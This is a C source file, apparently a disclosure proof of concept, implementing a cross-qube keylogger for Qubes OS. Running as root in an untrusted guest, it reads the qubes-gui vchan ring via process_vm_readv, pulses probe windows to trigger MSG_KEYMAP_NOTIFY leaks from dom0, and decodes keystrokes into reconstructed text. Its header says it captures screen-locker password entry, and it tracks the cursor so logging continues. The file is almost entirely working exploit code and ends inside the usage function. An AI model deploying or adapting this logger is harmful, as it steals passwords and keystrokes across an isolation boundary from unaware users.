/*
 * qubes_screenlock_logger.c - Cross-qube screen-locker key logger PoC (qubes-issues#11508).
 *
 * Runs ONLY inside an untrusted guest as root (refuses on dom0 with rc=3; non-root guest run exits rc=2
 * with a clear error because process_vm_readv on root qubes-gui requires root).
 *
 * Mechanism (cross-qube #11508 MSG_KEYMAP_NOTIFY leak):
 *  - xside (qubes-guid 4.3.18) sends MSG_KEYMAP_NOTIFY (dom0 XQueryKeymap of all 256 physical keys,
 *    which ignores keyboard grabs) on EnterNotify into our local_winid windows.
 *  - A small override_redirect=1 probe is pulsed under the cursor; each map pulse under the cursor
 *    produces EnterNotify and a 32-byte keymap in the vmside (qubes-gui) incoming vchan ring, read
 *    read-only via process_vm_readv from inside the guest.
 *  - Never-lose-cursor loop (like the issue's C logger loop): probe tracks cursor via ring MSG_MOTION,
 *    counts consecutive empty cycles as misses, and when cursor leaves probe (--miss-limit, default 4)
 *    automatically re-finds cursor position and resumes logging without ever exiting.
 *  - Locker pointer-grab note (xfce4-screensaver): while locker holds an active POINTER grab on an idle
 *    lock screen, X11 delivers no EnterNotify to guest windows (0 keymaps). On user wake/password entry
 *    locker releases pointer grab while still holding keyboard grab -> logging works during password entry.
 *
 * Safety / non-interference:
 *  - Presses no fake keys, warps no pointer, takes no grabs, never changes dom0 focus, never writes guest agent memory.
 *  - Do NOT combine with window-count overflow (#11465): xside aborts in _XReply with 0 keymaps.
 *
 * Build (no X11 -devel headers needed; links against runtime libX11.so.6 and libc.so.6):
 *   gcc -O2 -Wall -Wextra -Werror qubes_screenlock_logger.c -o qubes_screenlock_logger -l:libX11.so.6
 *
 * Run inside guest as root (auto-finds cursor via one brief white flash when --pos omitted;
 * cursor must stay inside probe on dom0 for continuous logging):
 *   sudo ./qubes_screenlock_logger
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stddef.h>
#include <stdlib.h>
#include <string.h>
#include <signal.h>
#include <time.h>
#include <unistd.h>
#include <dirent.h>
#include <stdarg.h>
#include <sys/uio.h>
#include <pthread.h>

typedef void Display;
typedef unsigned long Window;
typedef int Bool;

typedef struct {
    unsigned long bg_pixmap;
    unsigned long bg_pixel;
    unsigned long bd_pixmap;
    unsigned long bd_pixel;
    int bd_width;
    int bit_gravity;
    int win_gravity;
    int backing_store;
    unsigned long backing_planes;
    unsigned long backing_pixel;
    int save_under;
    long event_mask;
    long do_not_propagate_mask;
    int override_redirect;
    unsigned long colormap;
    unsigned long cursor;
} LocalXA;
_Static_assert(sizeof(LocalXA) == 112, "LocalXA size must be 112 on LP64");
_Static_assert(offsetof(LocalXA, bg_pixel) == 8, "bg_pixel offset 8");
_Static_assert(offsetof(LocalXA, override_redirect) == 88, "override_redirect offset 88");

#define INPUT_OUTPUT_CLASS 1
#define CW_BACK_PIXEL (1UL << 1)
#define CW_OVERRIDE_REDIRECT (1UL << 9)

extern Display *XOpenDisplay(const char *);
extern int XCloseDisplay(Display *);
extern Window XDefaultRootWindow(Display *);
extern Window XCreateWindow(Display *, Window, int, int, unsigned int, unsigned int,
                            unsigned int, int, unsigned int, void *, unsigned long, void *);
extern int XDestroyWindow(Display *, Window);
extern int XMapWindow(Display *, Window);
extern int XUnmapWindow(Display *, Window);
extern int XMoveWindow(Display *, Window, int, int);
extern int XStoreName(Display *, Window, const char *);
extern int XGetWindowAttributes(Display *, Window, void *);
extern int XFlush(Display *);
extern int XSync(Display *, Bool);
extern int XDefaultScreen(Display *);
extern int XDisplayWidth(Display *, int);
extern int XDisplayHeight(Display *, int);

extern long process_vm_readv(pid_t pid, const struct iovec *local_iov, unsigned long liovcnt,
                             const struct iovec *remote_iov, unsigned long riovcnt,
                             unsigned long flags);

static const int DEFAULT_POOL26[26] = {
    24,25,26,27,28,29,30,31,32,33,38,39,40,41,42,43,44,45,46,52,53,54,55,56,57,58
};
static const char DEFAULT_LABEL26[26] = {
    'q','w','e','r','t','y','u','i','o','p',
    'a','s','d','f','g','h','j','k','l',
    'z','x','c','v','b','n','m'
};

static volatile sig_atomic_t g_stop = 0;

static long long mus_now(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000000LL + ts.tv_nsec / 1000;
}

static long long eus_now(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    return ts.tv_sec * 1000000LL + ts.tv_nsec / 1000;
}


static int is_dom0_host(void)
{
    FILE *f = fopen("/proc/xen/capabilities", "r");
    char buf[256];
    int found = 0;
    if (f) {
        while (fgets(buf, sizeof(buf), f)) {
            if (strstr(buf, "control_d") != NULL) found = 1;
        }
        fclose(f);
    }
    return found;
}

static int bit_of_keymap(const unsigned char km[32], int kc)
{
    return (km[kc >> 3] >> (kc & 7)) & 1;
}

/* GUI protocol constants from qubes-gui-protocol.h */
enum {
    P_MSG_KEYPRESS = 124,
    P_MSG_BUTTON = 125,
    P_MSG_MOTION = 126,
    P_MSG_CROSSING = 127,
    P_MSG_FOCUS = 128,
    P_MSG_DESTROY = 131,
    P_MSG_MAP = 132,
    P_MSG_CONFIGURE = 134,
    P_MSG_CLOSE = 137,
    P_MSG_CLIPBOARD_REQ = 139,
    P_MSG_CLIPBOARD_DATA = 140,
    P_MSG_KEYMAP_NOTIFY = 142,
    P_MSG_WINDOW_FLAGS = 145,
    P_MSG_WINDOW_DUMP_ACK = 149,
    P_MSG_CLIPBOARD_DATA_IMAGE = 150,
    P_MSG_WINDOW_DMABUF_ACK = 152,
    P_MSG_MIN_VALID = 124,
    P_MSG_MAX_VALID = 153 /* MSG_MAX in protocol 1.10 */
};

#define MAX_BODY_BYTES (4 * 1024 * 1024)
#define MAX_CLIPBOARD_TEXT_LEN 256001U

/* Strict validation + body byte length for daemon->agent (xside -> vmside) messages.
 * write_message macro always sets hdr.untrusted_len = sizeof(body) and write_struct zero-body
 * senders set untrusted_len = 0 (verified in include/txrx.h and xside source).
 * Returns exact body byte length >= 0, -2 for a valid large CLIPBOARD_DATA_IMAGE frame that must
 * be skipped via skip_rem (too large for sbuf), or -1 if header is invalid for this ring. */
static int hdr_body_len_valid(uint32_t type, uint32_t window, uint32_t untrusted_len)
{
    switch (type) {
        case P_MSG_KEYPRESS:
        case P_MSG_BUTTON:
        case P_MSG_CONFIGURE:
            return (untrusted_len == 20) ? 20 : -1;
        case P_MSG_MOTION:
            return (untrusted_len == 16) ? 16 : -1;
        case P_MSG_CROSSING:
            return (untrusted_len == 28) ? 28 : -1;
        case P_MSG_FOCUS:
            return (untrusted_len == 12) ? 12 : -1;
        case P_MSG_MAP:
        case P_MSG_WINDOW_FLAGS:
            return (untrusted_len == 8) ? 8 : -1;
        case P_MSG_DESTROY:
        case P_MSG_CLOSE:
        case P_MSG_CLIPBOARD_REQ:
        case P_MSG_WINDOW_DUMP_ACK:
            return (untrusted_len == 0) ? 0 : -1;
        case P_MSG_KEYMAP_NOTIFY:
            /* xside always sends MSG_KEYMAP_NOTIFY with hdr.window = 0, sizeof(keys) = 32 */
            return (window == 0 && untrusted_len == 32) ? 32 : -1;
        case P_MSG_WINDOW_DMABUF_ACK:
            return (untrusted_len == 4) ? 4 : -1;
        case P_MSG_CLIPBOARD_DATA:
            return (untrusted_len <= MAX_CLIPBOARD_TEXT_LEN) ? (int)untrusted_len : -1;
        case P_MSG_CLIPBOARD_DATA_IMAGE:
            if (untrusted_len >= 8 && untrusted_len <= 64U * 1024U * 1024U + 8U && ((untrusted_len - 8U) & 3U) == 0) {
                return (untrusted_len <= (uint32_t)MAX_BODY_BYTES) ? (int)untrusted_len : -2;
            }
            return -1;
        default:
            return -1;
    }
}

typedef struct {
    uint64_t start, end;
    int r, w;
} Vma;

static int in_vma_list(uint64_t x, const Vma *v, int n)
{
    for (int i = 0; i < n; i++) {
        if (x >= v[i].start && x < v[i].end) return 1;
    }
    return 0;
}

static int read_remote(pid_t pid, uint64_t addr, void *buf, size_t n)
{
    struct iovec lv = { buf, n };
    struct iovec rv = { (void *)(uintptr_t)addr, n };
    return process_vm_readv(pid, &lv, 1, &rv, 1, 0) == (long)n;
}

typedef struct {
    pid_t vpid;
    uint64_t in_ctl;     /* shared control: uint32 consumed at +0, uint32 produced at +4 */
    uint64_t in_data;    /* ring data buffer */
    uint32_t rsize;      /* ring bytes (1 << order) */
    uint32_t rmask;      /* rsize - 1 */
    unsigned char *ring; /* snapshot buffer of ring bytes */
    unsigned char *sbuf; /* reassembly buffer */
    size_t sb_len;
    uint64_t sb_base_abs;
    uint32_t prod_last;
    uint64_t prod_cum;
    int synced;
    size_t skip_rem;

    long long msg_count;
    long long keymap_count;
    long long desyncs;
    long long ring_overruns;
} RingTap;

static pid_t find_vmside_pid(void)
{
    pid_t pid = 0;
    DIR *d = opendir("/proc");
    struct dirent *de;
    while (d && (de = readdir(d)) != NULL) {
        if (de->d_name[0] < '0' || de->d_name[0] > '9') continue;
        if (strlen(de->d_name) >= 16) continue;
        char p[64];
        snprintf(p, sizeof(p), "/proc/%s/comm", de->d_name);
        FILE *f = fopen(p, "r");
        if (!f) continue;
        char comm[64] = {0};
        if (fgets(comm, sizeof(comm), f)) {
            if (strncmp(comm, "qubes-gui\n", 10) == 0 || strncmp(comm, "qubes-gui-agent\n", 16) == 0) {
                pid = (pid_t)atoi(de->d_name);
            }
        }
        fclose(f);
        if (pid) break;
    }
    if (d) closedir(d);
    return pid;
}

static int ring_tap_init(RingTap *rt, pid_t override_pid)
{
    memset(rt, 0, sizeof(*rt));
    pid_t pid = override_pid > 0 ? override_pid : find_vmside_pid();
    if (!pid) {
        fprintf(stderr, "qubes_screenlock_logger: guest qubes-gui (vmside) process not found\n");
        return 2;
    }
    rt->vpid = pid;

    char mp[64];
    snprintf(mp, sizeof(mp), "/proc/%d/maps", pid);
    FILE *mf = fopen(mp, "r");
    if (!mf) {
        fprintf(stderr, "qubes_screenlock_logger: cannot open %s (run as root in guest; qubes-gui runs as root)\n", mp);
        return 2;
    }
    Vma gnt[64]; int ng = 0;
    Vma rw[2048]; int nrw = 0;
    char line[512];
    while (fgets(line, sizeof(line), mf)) {
        unsigned long long a, b;
        char perms[8], path[256];
        path[0] = '\0';
        int nf = sscanf(line, "%llx-%llx %7s %*s %*s %*s %255[^\n]", &a, &b, perms, path);
        if (nf < 3) continue;
        Vma v;
        v.start = a; v.end = b;
        v.r = strchr(perms, 'r') != NULL;
        v.w = strchr(perms, 'w') != NULL;
        if (strstr(path, "gntalloc") && ng < 64) gnt[ng++] = v;
        if (v.r && v.w && nrw < 2048 && b - a <= (64ULL << 20)) rw[nrw++] = v;
    }
    fclose(mf);
    if (ng == 0) {
        fprintf(stderr, "qubes_screenlock_logger: no /dev/xen/gntalloc mappings in qubes-gui pid %d\n", pid);
        return 2;
    }

    uint64_t in_ctl = 0, in_data = 0;
    unsigned order = 0;
    for (int i = 0; i < nrw && !in_ctl; i++) {
        uint64_t a = rw[i].start;
        size_t sz = (size_t)(rw[i].end - rw[i].start);
        if (sz < 0x50 || sz > (16ULL << 20)) continue;
        unsigned char *buf = malloc(sz);
        if (!buf) break;
        if (!read_remote(pid, a, buf, sz)) { free(buf); continue; }
        for (size_t off = 0; off + 0x50 <= sz; off += 8) {
            uint64_t p20, p28, p38, p40;
            uint32_t ord;
            memcpy(&p20, buf + off + 0x20, 8);
            memcpy(&p28, buf + off + 0x28, 8);
            memcpy(&ord, buf + off + 0x30, 4);
            memcpy(&p38, buf + off + 0x38, 8);
            memcpy(&p40, buf + off + 0x40, 8);
            if (ord < 10 || ord > 20) continue;
            if (!in_vma_list(p20, gnt, ng) || !in_vma_list(p28, gnt, ng)) continue;
            if (!in_vma_list(p40, gnt, ng)) continue;
            if (p38 != p20 + 8) continue;
            in_ctl = p20; in_data = p28; order = ord;
            break;
        }
        free(buf);
    }
    if (!in_ctl) {
        fprintf(stderr, "qubes_screenlock_logger: failed to locate libxenvchan_t (process_vm_readv blocked by permissions?)\n");
        return 3;
    }

    rt->in_ctl = in_ctl;
    rt->in_data = in_data;
    rt->rsize = 1u << order;
    rt->rmask = rt->rsize - 1;
    rt->ring = malloc(rt->rsize);
    rt->sbuf = malloc((size_t)rt->rsize + MAX_BODY_BYTES + 64);
    if (!rt->ring || !rt->sbuf) return 4;

    /* Sync stream start to a guaranteed message boundary when ring is momentarily empty (cons == prod). */
    unsigned char c[8];
    uint32_t prod = 0, cons = 0;
    int got_empty = 0;
    for (int t = 0; t < 400; t++) {
        if (!read_remote(pid, in_ctl, c, 8)) { usleep(200); continue; }
        memcpy(&cons, c, 4); memcpy(&prod, c + 4, 4);
        if (cons == prod) { got_empty = 1; break; }
        usleep(200);
    }
    if (!got_empty) {
        if (!read_remote(pid, in_ctl, c, 8)) {
            fprintf(stderr, "qubes_screenlock_logger: process_vm_readv on vchan control failed (permission denied?)\n");
            return 3;
        }
        memcpy(&prod, c + 4, 4);
    }
    rt->prod_last = prod;
    rt->prod_cum = prod;
    rt->sb_base_abs = prod;
    rt->synced = got_empty ? 1 : 0;
    return 0;
}

/* Validate frame chain from buf start. Tolerates one trailing incomplete frame (header/body in flight
 * in real_write_message's two separate libvchan_write calls). Returns count of valid complete frames
 * (>= 0 only when alignment is clean from byte 0), or -1 on invalid header. */
static int chain_valid_from(const unsigned char *buf, size_t avail, size_t *end_pos)
{
    size_t p = 0;
    int cnt = 0;
    while (p + 12 <= avail) {
        uint32_t t, w, u;
        memcpy(&t, buf + p, 4);
        memcpy(&w, buf + p + 4, 4);
        memcpy(&u, buf + p + 8, 4);
        int bl = hdr_body_len_valid(t, w, u);
        if (bl < 0) return -1;
        if (p + 12 + (size_t)bl > avail) {
            *end_pos = p;
            return cnt; /* valid frames then in-flight trailing frame body */
        }
        p += 12 + (size_t)bl;
        cnt++;
    }
    *end_pos = p;
    /* p == avail or <12 trailing header bytes */
    return cnt;
}

/* Pump ring once; emits messages via callbacks. pos_cb receives window-relative rx, ry. */
typedef void (*KmCb)(const unsigned char *kb32, long long t_ep_us, void *ctx);
typedef void (*PosCb)(uint32_t wid, double rx, double ry, int kind, long long t_ep_us, long long t_snap_mus, void *ctx);

/* Monotonic timestamps (us) of this cycle's XMapWindow / XUnmapWindow issue, set by main loop. */

static void ring_poll(RingTap *rt, long long snap_off_us, KmCb km_cb, PosCb pos_cb,
                      void *ctx, Window probe_xid)
{
    long long te_pre = eus_now() - snap_off_us;
    unsigned char ct_a[8], ct_b[8];
    struct iovec lv[3] = { { ct_a, 8 }, { rt->ring, rt->rsize }, { ct_b, 8 } };
    struct iovec rv[3] = {
        { (void *)(uintptr_t)rt->in_ctl, 8 },
        { (void *)(uintptr_t)rt->in_data, rt->rsize },
        { (void *)(uintptr_t)rt->in_ctl, 8 }
    };
    long got = process_vm_readv(rt->vpid, lv, 3, rv, 3, 0);
    long long t_snap_mus = mus_now();
    long long te_post = eus_now() - snap_off_us;
    long long te_poll = (te_pre + te_post) / 2;
    if (got != (long)(16 + rt->rsize)) return;

    uint32_t pa, pb;
    memcpy(&pa, ct_a + 4, 4); memcpy(&pb, ct_b + 4, 4);
    if (pa != pb) return; /* writer appended during ring copy -> retry next tick */

    uint32_t prod = pb;
    uint32_t dp = prod - rt->prod_last;
    rt->prod_last = prod;
    if (dp == 0) return;
    if (dp > rt->rsize) {
        rt->ring_overruns++;
        rt->sb_len = 0;
        rt->sb_base_abs = prod;
        rt->synced = 0;
        rt->skip_rem = 0;
        return;
    }
    uint32_t si = (prod - dp) & rt->rmask;
    size_t cap = (size_t)rt->rsize + MAX_BODY_BYTES;
    for (uint32_t k = 0; k < dp; k++) {
        unsigned char b = rt->ring[(si + k) & rt->rmask];
        if (rt->skip_rem > 0) { rt->skip_rem--; continue; }
        if (rt->sb_len >= cap) {
            /* should not happen since max buffered frame <= MAX_BODY_BYTES; drop oldest byte defensively */
            memmove(rt->sbuf, rt->sbuf + 1, rt->sb_len - 1);
            rt->sb_len--;
            rt->synced = 0;
        }
        rt->sbuf[rt->sb_len++] = b;
    }

    if (!rt->synced) {
        for (size_t i = 0; i + 12 <= rt->sb_len; i++) {
            size_t endp = 0;
            int cnt = chain_valid_from(rt->sbuf + i, rt->sb_len - i, &endp);
            /* With strict hdr_body_len_valid, KEYMAP_NOTIFY header is a 12-byte exact pattern
             * (type=142, window=0, u=32). Require 1 complete valid frame (or 2 when enough bytes). */
            if (cnt >= 1) {
                if (endp == 0 || endp > rt->sb_len - i) continue;
                /* ensure at least one complete frame ends at endp and drop bytes before i */
                size_t drop = i;
                memmove(rt->sbuf, rt->sbuf + drop, rt->sb_len - drop);
                rt->sb_len -= drop;
                rt->sb_base_abs += drop;
                rt->synced = 1;
                break;
            }
        }
        if (!rt->synced) {
            if (rt->sb_len > 8192) {
                size_t drop = rt->sb_len - 4096;
                memmove(rt->sbuf, rt->sbuf + drop, rt->sb_len - drop);
                rt->sb_len -= drop;
                rt->sb_base_abs += drop;
            }
            return;
        }
    }

    size_t p = 0;
    while (p + 12 <= rt->sb_len) {
        uint32_t t, w, u;
        memcpy(&t, rt->sbuf + p, 4);
        memcpy(&w, rt->sbuf + p + 4, 4);
        memcpy(&u, rt->sbuf + p + 8, 4);
        int bl = hdr_body_len_valid(t, w, u);
        if (bl == -1) {
            /* Genuine framing error (never happens at real frame boundary): mark unsynced and
             * let next tick's chain_valid_from resync on buffered bytes without p++ false-locking. */
            rt->desyncs++;
            rt->synced = 0;
            size_t consumed = p; /* drop header byte region before bad frame via offset p+1 */
            if (consumed == 0) consumed = 1;
            memmove(rt->sbuf, rt->sbuf + consumed, rt->sb_len - consumed);
            rt->sb_len -= consumed;
            rt->sb_base_abs += consumed;
            return;
        }
        if (bl == -2) {
            size_t frame_total = 12U + (size_t)u;
            size_t avail_f = rt->sb_len - p;
            if (avail_f >= frame_total) {
                p += frame_total;
                continue;
            }
            /* Skip remaining frame bytes in future polls, drop consumed bytes including partial frame */
            rt->skip_rem = frame_total - avail_f;
            size_t drop = rt->sb_len; /* everything currently in sbuf belongs to this oversized frame tail */
            memmove(rt->sbuf, rt->sbuf + drop, 0);
            rt->sb_len = 0;
            rt->sb_base_abs += drop;
            return;
        }
        if (p + 12 + (size_t)bl > rt->sb_len) break; /* incomplete body -> wait for more bytes */

        rt->msg_count++;
        if (t == P_MSG_KEYMAP_NOTIFY && bl == 32) {
            rt->keymap_count++;
            if (km_cb) {
                unsigned char kb[32];
                memcpy(kb, rt->sbuf + p + 12, 32);
                km_cb(kb, te_poll, ctx);
            }
        } else if (pos_cb && (probe_xid == 0 || w == (uint32_t)probe_xid)) {
            if (t == P_MSG_MOTION && bl == 16) {
                int32_t mx, my;
                memcpy(&mx, rt->sbuf + p + 12, 4);
                memcpy(&my, rt->sbuf + p + 16, 4);
                pos_cb(w, (double)mx, (double)my, 0, te_poll, t_snap_mus, ctx);
            } else if (t == P_MSG_CROSSING && bl == 28) {
                uint32_t ctype, cmode;
                int32_t cx, cy;
                memcpy(&ctype, rt->sbuf + p + 12, 4);
                memcpy(&cx, rt->sbuf + p + 16, 4);
                memcpy(&cy, rt->sbuf + p + 20, 4);
                memcpy(&cmode, rt->sbuf + p + 28, 4);
                if (ctype == 7) {
                    pos_cb(w, (double)cx, (double)cy, cmode == 0 ? 1 : 3, te_poll, t_snap_mus, ctx);
                } else if (ctype == 8) {
                    pos_cb(w, (double)cx, (double)cy, 2, te_poll, t_snap_mus, ctx);
                }
            }
        }
        p += 12 + (size_t)bl;
    }
    if (p > 0) {
        memmove(rt->sbuf, rt->sbuf + p, rt->sb_len - p);
        rt->sb_len -= p;
        rt->sb_base_abs += p;
    }
}
/* Lock-free SPSC handoff from reader thread (process_vm_readv) to main thread (probe + printing). */
#define QCAP 8192
typedef struct {
    int type;          /* 1 = keymap, 2 = cursor pos */
    uint32_t wid;      /* window XID this pos event belongs to */
    int kind;          /* pos kind: 0 motion, 1 enter(kind1/3), 2 leave */
    double rx, ry;     /* window-relative pos */
    long long te_ep;   /* snapshot epoch us (minus snap_off) */
    long long t_mus;   /* reader snapshot monotonic us */
    unsigned char kb[32];
} QEv;

static QEv g_q[QCAP];
static unsigned g_qhead = 0; /* written only by reader */
static unsigned g_qtail = 0; /* written only by main */
static unsigned long long g_qdrop = 0;


static RingTap rt;
static Window g_probe_xid = 0;
static long long g_reader_off_us = 1000;

static void q_push(const QEv *e)
{
    unsigned h = g_qhead;
    unsigned nxt = (h + 1) & (QCAP - 1);
    if (nxt == __atomic_load_n(&g_qtail, __ATOMIC_ACQUIRE)) {
        g_qdrop++; /* main consumer backed up: drop rather than block reader */
        return;
    }
    g_q[h] = *e;
    __atomic_store_n(&g_qhead, nxt, __ATOMIC_RELEASE);
}

static void reader_km_cb(const unsigned char *kb, long long te, void *ctx)
{
    (void)ctx;
    QEv e;
    memset(&e, 0, sizeof(e));
    e.type = 1; e.te_ep = te; e.t_mus = mus_now();
    memcpy(e.kb, kb, 32);
    q_push(&e);
}

static void reader_pos_cb(uint32_t wid, double rx, double ry, int kind, long long te, long long t_snap_mus, void *ctx)
{
    (void)ctx;
    QEv e;
    memset(&e, 0, sizeof(e));
    e.type = 2; e.wid = wid; e.kind = kind;
    e.rx = rx; e.ry = ry;
    e.te_ep = te; e.t_mus = t_snap_mus;
    q_push(&e);
}

static volatile sig_atomic_t g_reader_pause = 0;

static void *reader_thread_main(void *arg)
{
    (void)arg;
    while (!g_stop && !g_reader_pause) {
        ring_poll(&rt, g_reader_off_us, reader_km_cb, reader_pos_cb, NULL, g_probe_xid);
        usleep(400);
    }
    return NULL;
}

static void key_label_text(int kc, char out[16])
{
    switch (kc) {
        case 65: snprintf(out, 16, "SPACE"); return;
        case 36: snprintf(out, 16, "ENTER"); return;
        case 22: snprintf(out, 16, "BS"); return;
        case 50: snprintf(out, 16, "SHIFT_L"); return;
        case 62: snprintf(out, 16, "SHIFT_R"); return;
        case 37: snprintf(out, 16, "CTRL_L"); return;
        case 105: snprintf(out, 16, "CTRL_R"); return;
        case 64: snprintf(out, 16, "ALT_L"); return;
        case 108: snprintf(out, 16, "ALT_R"); return;
        case 9: snprintf(out, 16, "ESC"); return;
        case 23: snprintf(out, 16, "TAB"); return;
        case 66: snprintf(out, 16, "CAPS"); return;
        case 111: snprintf(out, 16, "UP"); return;
        case 113: snprintf(out, 16, "LEFT"); return;
        case 114: snprintf(out, 16, "RIGHT"); return;
        case 116: snprintf(out, 16, "DOWN"); return;
        default: break;
    }
    if (kc >= 67 && kc <= 76) { snprintf(out, 16, "F%d", kc - 66); return; }
    if (kc >= 95 && kc <= 98) { snprintf(out, 16, "F%d", kc - 82); return; }
    for (int i = 0; i < 26; i++) {
        if (DEFAULT_POOL26[i] == kc) {
            char s[2] = { DEFAULT_LABEL26[i], 0 };
            snprintf(out, 16, "%s", s);
            return;
        }
    }
    snprintf(out, 16, "kc%d", kc);
}

#define MAX_POOL 256

typedef struct {
    int pool[MAX_POOL];
    int pool_n;
    int held[MAX_POOL];
    int shift_l, shift_r;
    long long key_lines;
    long long km_seen;
    long long km_nonzero;
    char recon[8192];
    size_t recon_len;
} SLCtx;

static int us_shifted_char(int kc, int shift)
{
    if (kc >= 24 && kc <= 33) {
        static const char lo[11] = "qwertyuiop";
        return shift ? (lo[kc - 24] - 'a' + 'A') : lo[kc - 24];
    }
    if (kc >= 38 && kc <= 46) {
        static const char lo[10] = "asdfghjkl";
        return shift ? (lo[kc - 38] - 'a' + 'A') : lo[kc - 38];
    }
    if (kc >= 52 && kc <= 58) {
        static const char lo[8] = "zxcvbnm";
        return shift ? (lo[kc - 52] - 'a' + 'A') : lo[kc - 52];
    }
    switch (kc) {
        case 10: return shift ? '!' : '1';
        case 11: return shift ? '@' : '2';
        case 12: return shift ? '#' : '3';
        case 13: return shift ? '$' : '4';
        case 14: return shift ? '%' : '5';
        case 15: return shift ? '^' : '6';
        case 16: return shift ? '&' : '7';
        case 17: return shift ? '*' : '8';
        case 18: return shift ? '(' : '9';
        case 19: return shift ? ')' : '0';
        case 20: return shift ? '_' : '-';
        case 21: return shift ? '+' : '=';
        case 65: return ' ';
        case 36: return '\n';
        case 23: return '\t';
        default: return 0;
    }
}

static void sl_handle_keymap(const unsigned char kb[32], long long te, SLCtx *c)
{
    c->km_seen++;
    int any = 0;
    for (int j = 0; j < 32; j++) if (kb[j]) { any = 1; break; }
    if (any) c->km_nonzero++;

    c->shift_l = bit_of_keymap(kb, 50);
    c->shift_r = bit_of_keymap(kb, 62);

    /* held[] starts all-zero (memset): a key already down in first snapshot emits its press. */
    for (int i = 0; i < c->pool_n; i++) {
        int kc = c->pool[i];
        int st = bit_of_keymap(kb, kc);
        if (st != c->held[i]) {
            c->held[i] = st;
            char lbl[16];
            key_label_text(kc, lbl);
            printf("KEY %lld %d %d %s\n", te, kc, st, lbl);
            c->key_lines++;
            if (st == 1) {
                if (kc == 22) {
                    if (c->recon_len > 0) c->recon_len--;
                    printf("CHAR %lld BS\n", te);
                } else if (kc == 36) {
                    if (c->recon_len + 1 < sizeof(c->recon)) c->recon[c->recon_len++] = '\n';
                    printf("CHAR %lld RET\n", te);
                } else {
                    int ch = us_shifted_char(kc, c->shift_l || c->shift_r);
                    if (ch) {
                        if (c->recon_len + 1 < sizeof(c->recon)) c->recon[c->recon_len++] = (char)ch;
                        printf("CHAR %lld %c\n", te, ch);
                    }
                }
            }
        }
    }
    fflush(stdout);
}

static int q_pop_ev(QEv *out)
{
    unsigned t = __atomic_load_n(&g_qtail, __ATOMIC_RELAXED);
    unsigned h = __atomic_load_n(&g_qhead, __ATOMIC_ACQUIRE);
    if (t == h) return 0;
    *out = g_q[t & (QCAP - 1)];
    __atomic_store_n(&g_qtail, (t + 1) & (QCAP - 1), __ATOMIC_RELEASE);
    return 1;
}

static volatile sig_atomic_t g_sl_stop = 0;
static void sl_sig(int s) { (void)s; g_sl_stop = 1; }


static void sync_ring_realign(RingTap *rt)
{
    unsigned char c[8]; uint32_t prod = 0, cons = 0; int got_empty = 0;
    for (int t = 0; t < 300; t++) {
        if (read_remote(rt->vpid, rt->in_ctl, c, 8)) {
            memcpy(&cons, c, 4); memcpy(&prod, c + 4, 4);
            if (cons == prod) { got_empty = 1; break; }
        }
        usleep(200);
    }
    if (!got_empty) {
        read_remote(rt->vpid, rt->in_ctl, c, 8); memcpy(&prod, c + 4, 4);
    }
    rt->prod_last = prod; rt->prod_cum = prod; rt->sb_len = 0; rt->sb_base_abs = prod; rt->skip_rem = 0;
    rt->synced = got_empty ? 1 : 0;
}

#define FLASH_TILES 16

/* Auto-pos helper state: captures latest EnterNotify position for one specific window. */
typedef struct {
    uint32_t wid;
    double last_rx, last_ry;
    int n_enter;
} ScanCtx;

static void scan_pos_cb(uint32_t wid, double rx, double ry, int kind, long long te, long long tmus, void *ctx)
{
    (void)te; (void)tmus;
    ScanCtx *s = (ScanCtx *)ctx;
    if (wid != s->wid) return;
    if (kind != 1 && kind != 3) return; /* EnterNotify only */
    s->last_rx = rx;
    s->last_ry = ry;
    s->n_enter++;
}

static long long g_pulse_km = 0;
static SLCtx *g_pulse_kctx = NULL;

static void pulse_km_cb(const unsigned char *kb, long long te, void *ctx)
{
    (void)ctx;
    g_pulse_km++;
    if (g_pulse_kctx) sl_handle_keymap(kb, te, g_pulse_kctx);
}

/* Synchronous map-pulse helper: ONLY call while reader thread is stopped/joined (main owns ring then).
 * Feeds all keymaps into g_pulse_kctx so held[]/RECON_TEXT stay continuous during recovery too. */
static int pulse_window(Display *dpy, Window w, int hold_ms, int grace_ms, RingTap *rt, ScanCtx *sc)
{
    sc->n_enter = 0;
    sc->last_rx = 0; sc->last_ry = 0;
    g_pulse_km = 0;
    XMapWindow(dpy, w);
    XSync(dpy, 0);
    long long tend = mus_now() + (long long)hold_ms * 1000LL;
    while (!g_sl_stop && mus_now() < tend) {
        ring_poll(rt, 1000, pulse_km_cb, scan_pos_cb, sc, 0);
        usleep(150);
    }
    XUnmapWindow(dpy, w);
    XSync(dpy, 0);
    long long tgr = mus_now() + (long long)grace_ms * 1000LL;
    while (!g_sl_stop && mus_now() < tgr) {
        ring_poll(rt, 1000, pulse_km_cb, scan_pos_cb, sc, 0);
        usleep(200);
    }
    return sc->n_enter;
}

/* Exact refinement of cursor offset along one axis when a window's origin may be force_on_screen-clamped. */
static int refine_axis_pos(Display *dpy, Window w, uint32_t wid, int axis, int gx, int gy, int start_pos,
                           int max_pos, RingTap *rt, int *out_pos, double *out_rel)
{
    ScanCtx sc; memset(&sc, 0, sizeof(sc)); sc.wid = wid;
    int px = gx, py = gy;
    if (axis == 1) py = start_pos; else px = start_pos;
    if (!pulse_window(dpy, w, 14, 16, rt, &sc)) return 0;
    double cur_rel = (axis == 1) ? sc.last_ry : sc.last_rx;
    int rc = start_pos;

    for (int p2 = start_pos + 1; p2 <= max_pos && !g_sl_stop; p2++) {
        if (axis == 1) py = p2; else px = p2;
        XMoveWindow(dpy, w, px, py);
        XSync(dpy, 0);
        if (pulse_window(dpy, w, 12, 16, rt, &sc)) {
            double nr = (axis == 1) ? sc.last_ry : sc.last_rx;
            if (nr != cur_rel) {
                *out_pos = p2; *out_rel = nr;
                return 1;
            }
            rc = p2;
        } else {
            *out_pos = rc; *out_rel = 0;
            return 1;
        }
    }
    *out_pos = rc; *out_rel = cur_rel;
    return 0;
}

static void usage_sl(const char *prog)
{
    printf("Usage: %s [options]\n", prog);
    printf("  Continuous cross-qube key logger (qubes-issues#11508 MSG_KEYMAP_NOTIFY leak).\n");
    printf("  Never stops on cursor loss: tracks cursor via ring motion/crossings and automatically\n");
    printf("  re-finds cursor whenever probe loses it, until --dur or SIGINT/SIGTERM.\n");
    printf("  Run inside guest as root (reads guest vchan ring via process_vm_readv on qubes-gui).\n");
    printf("  --pos X Y         initial probe top-left (skips initial search; still auto-recovers on loss)\n");
